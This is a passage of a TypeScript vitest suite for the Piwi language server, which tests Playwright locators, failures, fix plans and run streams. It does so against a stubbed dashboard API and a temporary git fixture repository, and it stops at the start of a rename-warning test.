import * as fs from 'node:fs';
import * as http from 'node:http';
import * as os from 'node:os';
import * as path from 'node:path';
import { execFileSync, spawn } from 'node:child_process';
import { PassThrough } from 'node:stream';
import * as net from 'node:net';
import type { AddressInfo } from 'node:net';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { afterAll, beforeAll, describe, expect, test } from 'vitest';
import {
  createMessageConnection,
  StreamMessageReader,
  StreamMessageWriter,
  type MessageConnection,
} from 'vscode-jsonrpc/node';
import { createConnection } from 'vscode-languageserver/node';
import type { LocatorIndex } from '@piwitests/core/locator-index';
import { DESKTOP_CHALLENGE_HEADER, DESKTOP_PROOF_HEADER, desktopTokenProof } from '@piwitests/core/desktop-proof';
import { buildSession, type RecordedStep } from '@piwitests/core/recording';
import { toStepsDocument } from '@piwitests/core/steps';
import { parseRecordChannel } from '@piwitests/core/ide-recorder';
import { requiredTagsGrepInvert } from '@piwitests/core/environments';
import { startServer } from '../src/server';
import { service as runService } from './run-fixtures';
import { committedTextAt } from '../src/workspace';
import type {
  AgentContextResult,
  ApplyPickResult,
  EnvironmentsResult,
  SetEnvironmentResult,
  FailuresResult,
  FileSummary,
  McpServersResult,
  Notice,
  PageCandidatesResult,
  RecordPlaceResult,
  RecordRequested,
  RecordResult,
  RecordingUpdate,
  RenderStepsResult,
  NewTestFileResult,
  RunCommand,
  RunEnded,
  CiSession,
  RunStatusResult,
  RunTestsArgs,
  ScreenshotResult,
  StatusResult,
  TestAtResult,
  TestItemsResult,
  TestTreeNode,
  TreeTest,
  TestsForFile,
  TraceResult,
} from '../src/protocol';
import type { LaunchRequest, ServiceToLauncher } from '../src/recorder/ipc';
import { ProjectOptionsError } from '../src/recorder/project-options';
import { CONFIG_NODE } from '../src/protocol';
import type { ListRunner } from '../src/test-listing';
import type { LauncherEvents } from '../src/recorder/sessions';

/** The record channel every test run the service builds names: a socket path and its token. */
const RECORD_CHANNEL = expect.stringMatching(/#[\w-]{16,}$/);

const use = (test: number, site: string, actions = ['click']) => ({
  test,
  actions,
  callSites: [site],
  projects: ['chromium'],
  branches: ['main'],
});

const INDEX: LocatorIndex = {
  projectId: 7,
  projectName: 'Acme Mugs',
  branch: null,
  defaultBranch: 'main',
  branches: [],
  builtAt: null,
  generatedAt: '2026-09-27T00:00:00Z',
  testIdAttributes: null,
  pages: ['/checkout'],
  tests: [
    { id: 1, title: 'pays', file: 'tests/checkout.spec.ts', suite: [], status: 'passed' },
    { id: 2, title: 'pays by card', file: 'tests/checkout.spec.ts', suite: [], status: 'flaky' },
    { id: 3, title: 'removes a row', file: 'tests/rows.spec.ts', suite: [], status: 'failed' },
  ],
  locators: [
    {
      locator: "getByRole('button', { name: 'Pay now' })",
      lastSeenAt: '',
      uses: [
        { ...use(0, 'tests/pages/checkout.page.ts:4:21'), pages: [0] },
        { ...use(1, 'tests/pages/checkout.page.ts:4:21'), pages: [0] },
      ],
    },
    {
      locator: "locator('.cart-row').nth(2)",
      lastSeenAt: '',
      uses: [{ ...use(2, 'tests/pages/checkout.page.ts:5:21'), pages: [0] }],
    },
  ],
  truncated: false,
};

const PAGE_OBJECT = [
  "import type { Page } from '@playwright/test';",
  'export class CheckoutPage {',
  '  constructor(private readonly page: Page) {}',
  '  pay = () => this.page.getByRole(\'button\', { name: "Pay now" });',
  "  row = () => this.page.locator('.cart-row').nth(2);",
  '}',
  '',
].join('\n');

const SPEC = ["import { test } from '@playwright/test';", '', "test('pays', async ({ page }) => {});", ''].join('\n');
/** A spec with a test of one title in each of two describe blocks, on lines 2 and 5 (0-based). */
const DESCRIBED = [
  "import { test } from '@playwright/test';",
  "test.describe('by card', () => {",
  "  test('pays', async () => {});",
  '});',
  "test.describe('by cash', () => {",
  "  test('pays', async () => {",
  '    test.slow();',
  '  });',
  '});',
  '',
].join('\n');
/**
 * A spec whose describe title is built at run time, holding a test of a title the catalog has once (line 3, 0-based)
 * and one of a title it has twice (line 4).
 */
const UNREAD = [
  "import { test } from '@playwright/test';",
  "const method = 'card';",
  'test.describe(`by ${method}`, () => {',
  "  test('pays', async () => {});",
  "  test('refunds', async () => {});",
  '});',
  '',
].join('\n');

/** The spec of the test that failed: through `checkout.row()` on line 7 (0-based 6), into the page object. */
const FAILING_SPEC = [
  "import { test } from '@playwright/test';",
  "import { CheckoutPage } from './pages/checkout.page';",
  '',
  "test('removes a row', async ({ page }) => {",
  '  const checkout = new CheckoutPage(page);',
  "  await page.goto('/checkout');",
  '  await checkout.row().click();',
  '});',
  '',
].join('\n');

const COMPONENT = '<template>\n  <button class="pay">\n    Pay now\n  </button>\n</template>\n';

/** The latest complete run on main: a CI run. */
const MAIN_RUN = {
  id: 41,
  status: 'failed',
  branch: 'main',
  startTime: '2026-09-27T10:00:00.000Z',
  totalTests: 3,
  passedTests: 1,
  failedTests: 1,
  flakyTests: 1,
  skippedTests: 0,
};

/** Its failure: through `checkout.row()` in the spec, into the page object. */
const ROW_FAILURE = {
  executionId: 900,
  testCaseId: 3,
  clusterId: 77,
  title: 'removes a row',
  file: 'tests/rows.spec.ts',
  line: 4,
  status: 'failed',
  headline: "locator('.cart-row').nth(2) was not found",
  location: '/ci/work/tests/pages/checkout.page.ts:5:21',
  message: "Error: locator.click: Timeout 5000ms exceeded.\nCall log:\n  - waiting for locator('.cart-row').nth(2)",
  frames: ['/ci/work/tests/pages/checkout.page.ts:5:21', '/ci/work/tests/rows.spec.ts:7:18'],
  traces: ['traces/900.zip'],
  screenshot: 'shots/900.png',
  duration: 5012,
};

/** What the instance answers with the runs laid over run #41, once a test sets it; with none laid over it otherwise. */
let laidOver: unknown = null;

/** The fixture repository's one commit, which run #41 ran at: the files the failures are followed from. */
let fixtureCommit = '';

/** What the instance answers for a run's arguments and the smoke selection's command, once a test sets them. */
let hostileMaterialization: unknown = null;
/** The tests the instance's selection preview names, with their specs and lines; none while null. */
let previewTests: unknown = null;
let hostileSelectionCommand: string | null = null;

/**
 * The API key of the service the tests of runs as they happen start: the stub streams the instance's events to that
 * key only, and is an instance without the route for every other.
 */
const RUNS_KEY = 'pd_runs';
/** The instance's event streams open with that key, which a test pushes events into. */
const instanceStreams = new Set<http.ServerResponse>();
/** One run's event streams, by run. */
const runStreams = new Map<number, Set<http.ServerResponse>>();
/** How many times each run's stream was asked for. */
const runStreamOpens = new Map<number, number>();
/** Runs as `GET /api/test-runs/:id` answers them. */
const runDetails = new Map<number, Record<string, unknown>>();
/** How long `GET /api/test-runs/:id` takes to answer a run as it stood when asked. */
let detailsDelayMs = 0;
/** What the instance answers project 7's run variables with; null answers 404, as an instance that predates them. */
let projectRunVariables: unknown = null;
/** What the instance answers project 7's environments with; null answers 404, as an instance that predates them. */
let projectEnvironments: unknown = null;
/** What the instance answers project 7's run variables for an environment with, by its id; none answers 404. */
const environmentRunVariables = new Map<number, unknown>();

/** An environment as `GET /api/projects/:id/environments` lists it. */
function environmentRecord(id: number, key: string, name: string, extra: Record<string, unknown> = {}) {
  return {
    id,
    key,
    name,
    description: null as string | null,
    aliases: [],
    runVariables: [],
    appFromCheckout: false,
    protected: false,
    requiredTags: [] as string[],
    envFile: null,
    position: id,
    discovered: false,
    archived: false,
    ...extra,
  };
}

/** An environment as the run variables route names it. */
function environmentForRun(record: ReturnType<typeof environmentRecord>) {
  const { id, key, name, protected: locked, requiredTags, envFile } = record;
  return { id, key, name, protected: locked, requiredTags, envFile };
}
/** Runs whose stream the instance answers with a 404, and the requests it refused, by run. */
const goneRunStreams = new Map<number, number>();
/** The run each ref names, as `latest-run?origin=editor&ref=` answers it. */
const refRuns = new Map<string, { id: number; status: string }>();
/** The `latest-run` lookups of each ref. */
const refLookups = new Map<string, number>();
/** What the instance answers that service with the runs laid over run #41, once a test sets it. */
let runsLaidOver: unknown = null;
/** The `branch-failures` reads of that service. */
let runsReads = 0;
/** The API key of the service the tests of the baseline start: the stub answers its chosen baselines. */
const BASELINE_KEY = 'pd_baseline';
/** The query of each `branch-failures` read of that service. */
const baselineReads: URLSearchParams[] = [];
/**
 * The API key of the service the tests of a slow instance start: the stub answers it as an instance from before the
 * catalog's search values and the selections resolved together, and holds its flake-lab and selections reads until a
 * test lets them through.
 */
const SLOW_KEY = 'pd_slow';
/** Lets the reads that service's stub holds through; null once called. */
let releaseSlow: (() => void) | null = null;
const slowReleased = new Promise<void>((resolve) => (releaseSlow = resolve));
/** The reads that service's stub held. */
let slowHeld = 0;

function openEvents(res: http.ServerResponse): void {
  res.writeHead(200, { 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-cache' });
  res.write(': connected\n\n');
}

const sendEvent = (res: http.ServerResponse, data: unknown) => res.write(`data: ${JSON.stringify(data)}\n\n`);

/** An event on the instance's stream. */
function pushInstanceEvent(
  event: { type: string; runId: number; projectId: number; status?: string } & Record<string, unknown>,
): void {
  for (const res of instanceStreams) sendEvent(res, event);
}

/** An event on one run's stream. */
function pushRunEvent(runId: number, type: string, data: Record<string, unknown>): void {
  for (const res of runStreams.get(runId) ?? []) sendEvent(res, { type, data, seq: 1, timestamp: Date.now() });
}

let dir = '';
let server: http.Server;
let url = '';
let client: MessageConnection;
let stop: () => void;
const runStatuses: RunStatusResult[] = [];
/** The fixture has no Playwright: its listing fails, unless a test lists its tests here. */
const NO_PLAYWRIGHT: ListRunner = () =>
  Promise.reject(new ProjectOptionsError('playwright-missing', 'Playwright is not installed in the fixture.'));
let listRunner: ListRunner = NO_PLAYWRIGHT;
const testItemsPushes: TestItemsResult[] = [];
/** The `piwi/failuresChanged` notifications of the first service, in order. */
const failuresChanges: FailuresResult[] = [];
const diagnostics = new Map<
  string,
  Array<{ message: string; code?: string; severity?: number; range: unknown; data?: unknown; source?: string }>
>();

function write(file: string, text: string): string {
  const full = path.join(dir, file);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, text);
  return full;
}

const uri = (file: string) => pathToFileURL(path.join(dir, file)).href;

async function waitFor<T>(read: () => T | undefined | Promise<T | undefined>, ms = 5000): Promise<T> {
  const start = Date.now();
  for (;;) {
    const value = await read();
    if (value !== undefined) return value;
    if (Date.now() - start > ms) throw new Error('timed out');
    await new Promise((r) => setTimeout(r, 20));
  }
}

beforeAll(async () => {
  server = http.createServer((req, res) => {
    res.setHeader('Content-Type', 'application/json');
    const u = req.url ?? '';
    const challenge = req.headers[DESKTOP_CHALLENGE_HEADER];
    if (u === '/api/health' && typeof challenge === 'string') {
      // The desktop app's proof of its token.
      void desktopTokenProof('pd_desktop', (server.address() as AddressInfo).port, challenge).then((proof) => {
        res.setHeader(DESKTOP_PROOF_HEADER, proof);
        res.end('{}');
      });
      return;
    }
    const runsKey = req.headers['x-api-key'] === RUNS_KEY;
    const slowKey = req.headers['x-api-key'] === SLOW_KEY;
    if (slowKey && releaseSlow && /^\/api\/projects\/7\/(flake-lab|selections)\b/.test(u)) {
      slowHeld++;
      void slowReleased.then(() => server.emit('request', req, res));
      return;
    }
    if (u === '/api/stream' && runsKey) {
      openEvents(res);
      instanceStreams.add(res);
      res.on('close', () => instanceStreams.delete(res));
      return;
    }
    const runStream = /^\/api\/test-runs\/(\d+)\/stream$/.exec(u);
    if (runStream && goneRunStreams.has(Number(runStream[1]))) {
      const id = Number(runStream[1]);
      goneRunStreams.set(id, goneRunStreams.get(id)! + 1);
      res.statusCode = 404;
      return res.end('{}');
    }
    const streamed = runStream ? runDetails.get(Number(runStream[1])) : undefined;
    if (runStream && streamed) {
      const id = Number(runStream[1]);
      runStreamOpens.set(id, (runStreamOpens.get(id) ?? 0) + 1);
      openEvents(res);
      const { status, totalTests, passedTests, failedTests, skippedTests } = streamed;
      sendEvent(res, {
        type: 'init',
        data: { id, status, totalTests, passedTests, failedTests, skippedTests },
        seq: 0,
      });
      // As the instance does for a run that is not running yet: its status, and the stream closes.
      if (status === 'initializing') {
        sendEvent(res, { type: 'run-finished', data: { status }, seq: 1 });
        return res.end();
      }
      const open = runStreams.get(id) ?? new Set();
      runStreams.set(id, open.add(res));
      res.on('close', () => open.delete(res));
      return;
    }
    const details = /^\/api\/test-runs\/(\d+)$/.exec(u);
    if (details && runDetails.has(Number(details[1]))) {
      const answer = JSON.stringify(runDetails.get(Number(details[1])));
      if (detailsDelayMs > 0) return void setTimeout(() => res.end(answer), detailsDelayMs);
      return res.end(answer);
    }
    if (u.startsWith('/api/projects/7/latest-run?')) {
      const query = new URL(u, url).searchParams;
      const ref = query.get('ref') ?? '';
      refLookups.set(ref, (refLookups.get(ref) ?? 0) + 1);
      const found = query.get('origin') === 'editor' ? refRuns.get(ref) : undefined;
      return res.end(JSON.stringify(found ?? null));
    }
    if (u === '/api/projects/menu') return res.end(JSON.stringify({ items: [{ id: 7, name: 'Acme Mugs' }] }));
    if (u === '/api/projects/7/run-variables') {
      if (projectRunVariables === null) res.statusCode = 404;
      return res.end(JSON.stringify(projectRunVariables ?? { message: 'Not found' }));
    }
    if (u.startsWith('/api/projects/7/run-variables?')) {
      const answer = environmentRunVariables.get(Number(new URL(u, url).searchParams.get('environment')));
      if (answer === undefined) res.statusCode = 404;
      return res.end(JSON.stringify(answer ?? { message: 'Not found' }));
    }
    if (u === '/api/projects/7/environments') {
      if (projectEnvironments === null) res.statusCode = 404;
      return res.end(JSON.stringify(projectEnvironments ?? { message: 'Not found' }));
    }
    const baselineKey = req.headers['x-api-key'] === BASELINE_KEY;
    if (u.startsWith('/api/projects/7/locator-index')) {
      const branches = [{ name: 'feature/x', lastSeenAt: '2026-09-27T00:00:00Z', tests: 3 }];
      return res.end(JSON.stringify(baselineKey ? { ...INDEX, branches } : INDEX));
    }
    if (u.startsWith('/api/projects/7/code-index')) {
      return res.end(
        JSON.stringify({
          files: ['src/components/CheckoutButton.vue'],
          tests: [INDEX.tests[0], INDEX.tests[1]],
          reach: [{ file: 0, tests: [0, 1], origin: 'client' }],
          builtAt: null,
          truncated: false,
        }),
      );
    }
    if (u === '/api/projects/7/test-cases/facets') {
      if (slowKey) {
        res.statusCode = 404;
        return res.end('{}');
      }
      return res.end(
        JSON.stringify({
          values: {
            tag: [
              { value: 'smoke', count: 2 },
              { value: 'checkout', count: 1 },
            ],
            feature: [{ value: 'Payments', count: 1 }],
          },
        }),
      );
    }
    if (u === '/api/projects/7/test-cases?limit=1000' && slowKey) {
      return res.end(JSON.stringify({ items: [{ tags: ['smoke', 'checkout'], feature: 'Payments' }] }));
    }
    if (u === '/api/projects/7/test-cases?sort=title&dir=asc&limit=1000&offset=0') {
      // The whole catalog: a path from a working directory above the config's folder, and a spec no longer there.
      return res.end(
        JSON.stringify({
          items: [
            {
              id: 1,
              title: 'pays',
              filePath: 'tests/checkout.spec.ts',
              status: 'passed',
              // Stored without their '@', the second one as an older instance kept it.
              tags: ['smoke', '@checkout', 'smoke'],
              owner: 'ada',
              avgDuration: 1234.4,
              lastDuration: 987.6,
            },
            { id: 3, title: 'removes a row', filePath: 'shop/tests/rows.spec.ts', status: 'failed' },
            { id: 9, title: 'was deleted', filePath: 'tests/gone.spec.ts', status: 'passed' },
          ],
          total: 3,
        }),
      );
    }
    if (u === '/api/projects/7/test-cases?limit=1000&file=tests%2Frows.spec.ts') {
      return res.end(
        JSON.stringify({
          items: [
            {
              // No failed count, as an older instance sends it: every run is in the pass rate.
              id: 3,
              title: 'removes a row',
              filePath: 'tests/rows.spec.ts',
              status: 'failed',
              totalRuns: 9,
              passedRuns: 6,
              lastDuration: 777,
            },
          ],
        }),
      );
    }
    if (u === '/api/projects/7/test-cases?limit=1000&file=tests%2Fdescribed.spec.ts') {
      // Two tests of one title, each in its own describe block.
      return res.end(
        JSON.stringify({
          items: [
            { id: 11, title: 'pays', filePath: 'tests/described.spec.ts', suitePath: 'by card', status: 'passed' },
            { id: 12, title: 'pays', filePath: 'tests/described.spec.ts', suitePath: 'by cash', status: 'failed' },
          ],
        }),
      );
    }
    if (u === '/api/projects/7/test-cases?limit=1000&file=tests%2Fskipped.spec.ts') {
      // A test skipped on every run, one never run, one that did not run last, one with no status, and one flaky lately.
      return res.end(
        JSON.stringify({
          items: [
            {
              id: 31,
              title: 'pays',
              filePath: 'tests/skipped.spec.ts',
              status: 'skipped',
              totalRuns: 3,
              passedRuns: 0,
              failedRuns: 0,
            },
            { id: 32, title: 'refunds', filePath: 'tests/skipped.spec.ts', status: 'never-run', totalRuns: 0 },
            {
              id: 33,
              title: 'ships',
              filePath: 'tests/skipped.spec.ts',
              status: 'didnotrun',
              totalRuns: 3,
              passedRuns: 2,
              failedRuns: 0,
            },
            { id: 34, title: 'voids', filePath: 'tests/skipped.spec.ts', status: null, totalRuns: 0 },
            {
              id: 35,
              title: 'holds',
              filePath: 'tests/skipped.spec.ts',
              status: 'flaky',
              totalRuns: 4,
              passedRuns: 4,
              failedRuns: 0,
            },
          ],
        }),
      );
    }
    if (u === '/api/projects/7/test-cases?limit=1000&file=tests%2Funread.spec.ts') {
      // One test of one title, two of another, in describe blocks the spec builds at run time.
      return res.end(
        JSON.stringify({
          items: [
            { id: 21, title: 'pays', filePath: 'tests/unread.spec.ts', suitePath: 'by card', status: 'passed' },
            { id: 22, title: 'refunds', filePath: 'tests/unread.spec.ts', suitePath: 'by card', status: 'passed' },
            { id: 23, title: 'refunds', filePath: 'tests/unread.spec.ts', suitePath: 'by cash', status: 'failed' },
          ],
        }),
      );
    }
    if (u.startsWith('/api/projects/7/test-cases')) {
      return res.end(
        JSON.stringify({
          items: [
            {
              // Two skipped runs, in no pass rate.
              id: 1,
              title: 'pays',
              filePath: 'tests/checkout.spec.ts',
              status: 'passed',
              totalRuns: 52,
              passedRuns: 48,
              failedRuns: 2,
            },
          ],
        }),
      );
    }
    if (u.startsWith('/api/projects/7/locator-alternatives')) {
      return res.end(
        JSON.stringify({
          items: [
            {
              testCaseId: 3,
              location: 'tests/pages/checkout.page.ts:5:21',
              method: 'locator',
              lastSeenAt: '2026-09-26T00:00:00Z',
              alternatives: [
                { locator: "locator('.cart-row').nth(2)", method: 'locator', args: {}, score: 20 },
                { locator: "getByRole('row', { name: /Mug/ })", method: 'getByRole', args: {}, score: 85 },
              ],
            },
          ],
        }),
      );
    }
    if (u.startsWith('/api/projects/7/branch-failures?') && baselineKey) {
      const query = new URL(u, url).searchParams;
      baselineReads.push(query);
      const answer = (run: Record<string, unknown> | null, failures: unknown[] = [], overlays: unknown[] = []) =>
        res.end(JSON.stringify({ run, overlays, failures, resolved: [] }));
      const ci = { ...MAIN_RUN, origin: 'ci', commit: fixtureCommit };
      if (query.get('run') === '119') {
        // A run on a developer's machine, chosen as the baseline.
        const local = { ...MAIN_RUN, id: 119, origin: 'local', commit: null };
        const failure = { ...ROW_FAILURE, executionId: 1190, source: 'baseline', runId: 119, screenshot: null };
        return answer(local, [failure]);
      }
      if (query.get('run')) {
        if (query.get('run') !== '118') {
          res.statusCode = 404;
          return res.end('{}');
        }
        const failure = { ...ROW_FAILURE, executionId: 1180, source: 'baseline', runId: 118 };
        return answer({ ...ci, id: 118, branch: 'feature/x' }, [failure]);
      }
      if (query.get('origin') === 'local') {
        if (query.get('branch') !== 'main') return answer(null);
        const overlay = {
          id: 60,
          status: 'failed',
          origin: 'local',
          isFullRun: false,
          startTime: '2026-09-27T11:00:00.000Z',
          commit: null,
          totalTests: 1,
          passedTests: 0,
          failedTests: 1,
          flakyTests: 0,
          skippedTests: 0,
        };
        const failure = { ...ROW_FAILURE, executionId: 600, source: 'overlay', runId: 60, isNew: true };
        return answer(null, [failure], [overlay]);
      }
      if (query.get('branch') === 'feature/x') return answer({ ...ci, id: 120, branch: 'feature/x' });
      if (query.get('branch') === 'main') return answer(ci, [ROW_FAILURE]);
      return answer(null);
    }
    if (u.startsWith('/api/projects/7/branch-failures?')) {
      const query = new URL(u, url).searchParams;
      const laid = query.get('overlays') === '1';
      if (runsKey) runsReads++;
      if (query.get('branch') !== 'main') {
        return res.end(
          JSON.stringify(laid ? { run: null, overlays: [], failures: [], resolved: [] } : { run: null, failures: [] }),
        );
      }
      const latest = {
        run: { ...MAIN_RUN, commit: fixtureCommit },
        failures: [ROW_FAILURE],
        // The run's one flaky test, as the run counts it.
        flaky: [
          {
            executionId: 950,
            testCaseId: 1,
            title: 'pays',
            file: 'tests/checkout.spec.ts',
            line: 3,
            browserName: 'chromium',
            retries: 1,
          },
        ],
      };
      const over = runsKey ? runsLaidOver : laidOver;
      return res.end(JSON.stringify(laid ? (over ?? { ...latest, overlays: [], resolved: [] }) : latest));
    }
    if (u === '/api/failure-clusters/77/fix-plan') {
      return res.end(
        JSON.stringify({
          cluster: { id: 77, title: 'Cart row not found', signature: 'sig' },
          diagnosis: {
            summary: 'The cart rows lost their class.',
            patch: [
              '--- a/tests/pages/checkout.page.ts',
              '+++ b/tests/pages/checkout.page.ts',
              '@@ -4,2 +4,2 @@',
              '   pay = () => this.page.getByRole(\'button\', { name: "Pay now" });',
              "-  row = () => this.page.locator('.cart-row').nth(2);",
              "+  row = () => this.page.getByRole('row').nth(2);",
              '',
            ].join('\n'),
            patchValidation: { status: 'applies', errors: [] },
          },
          edits: [],
          verify: { command: 'npx playwright test tests/checkout.spec.ts:3', expectation: 'The cluster resolves.' },
        }),
      );
    }
    if (u === '/api/failure-clusters/77/fix-plan?format=markdown') {
      res.setHeader('Content-Type', 'text/markdown');
      return res.end('# Fix plan — Cart row not found\n\nRun `npx playwright test tests/checkout.spec.ts:3`.\n');
    }
    if (u === '/api/test-run-cases/900/locator-healing') {
      return res.end(
        JSON.stringify({
          recommendation: { recommended: { locator: "getByRole('row', { name: /Mug/ })" } },
          edit: {
            filePath: 'tests/pages/checkout.page.ts',
            line: 5,
            oldLine: "  row = () => this.page.locator('.cart-row').nth(2);",
            newLine: "  row = () => this.page.getByRole('row', { name: /Mug/ });",
            unifiedDiff: null,
          },
        }),
      );
    }
    if (u === '/api/files/traces/900.zip' || u === '/api/files/shots/900.png') {
      res.setHeader('Content-Type', 'application/octet-stream');
      return res.end(Buffer.from('PK-stub'));
    }
    if (u === '/api/links?entityType=failure_cluster&entityId=77') {
      return res.end(
        JSON.stringify({
          items: [
            {
              url: 'https://jira.test/browse/SHOP-12',
              key: 'SHOP-12',
              title: 'Cart rows missing',
              statusText: 'In Progress',
            },
          ],
        }),
      );
    }
    if (u.startsWith('/api/links')) return res.end(JSON.stringify({ items: [] }));
    if (u === '/api/projects/7/quarantine?candidates=false') {
      return res.end(
        JSON.stringify({
          entries: [{ testCaseId: 1, ageMs: 5 * 86_400_000, consecutivePasses: 3, releaseProposed: false }],
          releaseAfterConsecutivePasses: 10,
        }),
      );
    }
    if (u === '/api/projects/7/selections?resolve=true') {
      const items = [
        {
          key: 'smoke',
          name: 'Smoke',
          resolved: {
            testCaseIds: [1],
            command: hostileSelectionCommand ?? 'npx playwright test tests/checkout.spec.ts:3',
          },
        },
        { key: 'failed', name: null, resolved: { testCaseIds: [3], command: 'npx playwright test --grep x' } },
      ];
      // An instance that does not read `resolve` lists the selections alone.
      return res.end(JSON.stringify({ items: slowKey ? items.map(({ resolved: _, ...s }) => s) : items }));
    }
    if (u === '/api/projects/7/selections/smoke/resolve' && slowKey) {
      return res.end(
        JSON.stringify({
          tests: [{ testCaseId: 1 }],
          materialization: {
            args: ['tests/checkout.spec.ts:3'],
            command: 'npx playwright test tests/checkout.spec.ts:3',
          },
        }),
      );
    }
    if (u === '/api/projects/7/selections/failed/resolve' && slowKey) {
      return res.end(
        JSON.stringify({
          tests: [{ testCaseId: 3 }],
          materialization: { args: [], command: 'npx playwright test --grep x' },
        }),
      );
    }
    if (u === '/api/projects/7/timeout-opportunities') {
      return res.end(
        JSON.stringify({
          items: [
            {
              testCaseId: 1,
              kind: 'stale-slow',
              timeout: 90000,
              p95: 4100,
              recommendedTimeout: null,
              estimatedSavingMs: 0,
            },
            {
              testCaseId: 12,
              kind: 'stale-slow',
              timeout: 90000,
              p95: 4100,
              recommendedTimeout: null,
              estimatedSavingMs: 0,
            },
            {
              testCaseId: 21,
              kind: 'stale-slow',
              timeout: 90000,
              p95: 4100,
              recommendedTimeout: null,
              estimatedSavingMs: 0,
            },
            {
              testCaseId: 22,
              kind: 'stale-slow',
              timeout: 90000,
              p95: 4100,
              recommendedTimeout: null,
              estimatedSavingMs: 0,
            },
          ],
        }),
      );
    }
    if (u.startsWith('/api/projects/7/flake-lab?')) {
      return res.end(
        JSON.stringify({
          tests: [
            {
              testCaseId: 1,
              state: 'reproduced',
              nextCommand: 'npx @piwitests/reporter flake verify 1',
              flaky: true,
              reproducedBy: 'delay GET /api/cart 1.8 s',
              flakeRate: 0.18,
              suspect: {
                id: 'slow-route:GET /api/cart',
                label: 'slow GET /api/cart',
                standing: 'reproduced',
                lab: 'reproduced 7 of 10',
              },
            },
            {
              testCaseId: 3,
              state: 'untested',
              nextCommand: 'npx @piwitests/reporter flake 3',
              flaky: false,
              reproducedBy: null,
              flakeRate: null,
              suspect: {
                id: 'slow-route:GET /api/rows',
                label: 'slow GET /api/rows',
                standing: 'untested',
                lab: 'untested',
              },
              untestedSuspects: 2,
            },
          ],
        }),
      );
    }
    if (u.startsWith('/api/projects/7/flaky-tests')) {
      return res.end(
        JSON.stringify({ items: [{ testCaseId: 1, score: 42, wastedCiMinutes: 12.4, rootCause: 'timing' }] }),
      );
    }
    if (u === '/api/projects/7/test-functions') {
      const entry = (id: number, name: string, urlPattern: string | null) => ({
        id,
        name,
        kind: 'page-object-method',
        module: 'tests/pages/checkout.page.ts',
        receiver: 'checkoutPage',
        importName: 'CheckoutPage',
        params: [{ name: 'amount', type: 'string' }],
        urlPattern,
        steps: [{ action: 'fill', target: { testId: 'not-on-the-page' } }],
        paramSources: [],
      });
      return res.end(
        JSON.stringify({
          testFunctions: [{ entry: entry(1, 'pay', '**/checkout') }, { entry: entry(2, 'login', '**/login') }],
        }),
      );
    }
    if (u === '/api/projects/7/feature-map') return res.end(JSON.stringify({ features: [{ key: 'Cart' }] }));
    if (u === '/api/projects/7/selections/preview') {
      return res.end(
        JSON.stringify({
          ...(previewTests ? { tests: previewTests } : {}),
          materialization: hostileMaterialization ?? {
            args: ['tests/checkout.spec.ts:3'],
            command: 'npx playwright test tests/checkout.spec.ts:3',
          },
        }),
      );
    }
    res.statusCode = 404;
    res.end('{}');
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;

  dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'piwi-editor-')));
  const git = (...args: string[]) =>
    execFileSync('git', ['-c', 'user.email=t@example.com', '-c', 'user.name=t', ...args], {
      cwd: dir,
      stdio: 'ignore',
    });
  git('init', '-q', '-b', 'main');
  write('playwright.config.ts', 'export default {};\n');
  write('src/components/CheckoutButton.vue', COMPONENT);
  write('tests/pages/checkout.page.ts', PAGE_OBJECT);
  write('tests/checkout.spec.ts', SPEC);
  write('tests/rows.spec.ts', FAILING_SPEC);
  write('src/unreached.ts', "export const x = 'y';\n");
  write('app/pages/checkout.vue', '<template><div /></template>\n');
  git('add', '.');
  git('commit', '-q', '-m', 'init');
  fixtureCommit = execFileSync('git', ['rev-parse', 'HEAD'], { cwd: dir, encoding: 'utf-8' }).trim();

  const toServer = new PassThrough();
  const toClient = new PassThrough();
  stop = startServer(createConnection(toServer, toClient), {
    env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
    debounceMs: 10,
    listTests: (configFile, args) => listRunner(configFile, args),
  });
  client = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
  client.onNotification('piwi/testItemsChanged', (p: TestItemsResult) => {
    testItemsPushes.push(p);
  });
  client.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: never[] }) => {
    diagnostics.set(p.uri, p.diagnostics);
  });
  client.onNotification('piwi/runStatusChanged', (p: RunStatusResult) => {
    runStatuses.push(p);
  });
  client.onNotification('piwi/failuresChanged', (p: FailuresResult) => {
    failuresChanges.push(p);
  });
  client.listen();
  const init = await client.sendRequest('initialize', {
    processId: null,
    rootUri: null,
    capabilities: {},
    workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
  });
  expect(init).toMatchObject({ capabilities: { hoverProvider: true } });
  await client.sendNotification('initialized', {});
  // The indexes are fetched in the background, the code index after the latest run's failures: wait until the
  // status shows both.
  await waitFor(() => (ready ? true : undefined));
});

let ready = false;
const pollStatus = setInterval(async () => {
  if (!client || ready) return;
  const status = (await client.sendRequest('piwi/status').catch(() => null)) as StatusResult | null;
  const context = status?.contexts[0];
  ready = !!context?.connected && context.reachedFiles > 0;
}, 30);

afterAll(async () => {
  clearInterval(pollStatus);
  stop?.();
  client?.dispose();
  server.closeAllConnections();
  await new Promise<void>((resolve) => server.close(() => resolve()));
  fs.rmSync(dir, { recursive: true, force: true });
});

function open(file: string, text: string, version = 1) {
  diagnostics.delete(uri(file));
  return client.sendNotification('textDocument/didOpen', {
    textDocument: { uri: uri(file), languageId: file.endsWith('.vue') ? 'vue' : 'typescript', version, text },
  });
}

/** An edit of an open document, sent as its whole new text. */
function change(file: string, text: string, version: number) {
  return client.sendNotification('textDocument/didChange', {
    textDocument: { uri: uri(file), version },
    contentChanges: [{ text }],
  });
}

describe('the Piwi language server', () => {
  test('reports its context', async () => {
    const status = (await client.sendRequest('piwi/status')) as StatusResult;
    expect(status.contexts).toEqual([
      expect.objectContaining({
        root: dir,
        connected: true,
        source: 'environment',
        projectName: 'Acme Mugs',
        branch: 'main',
        locators: 2,
        reachedFiles: 1,
      }),
    ]);
  });

  test('warns on the line of an unsaved rename that breaks locators, and fixes the call sites', async () => {
    await open('src/components/CheckoutButton.vue', COMPONENT.replace('Pay now', 'Pay'));
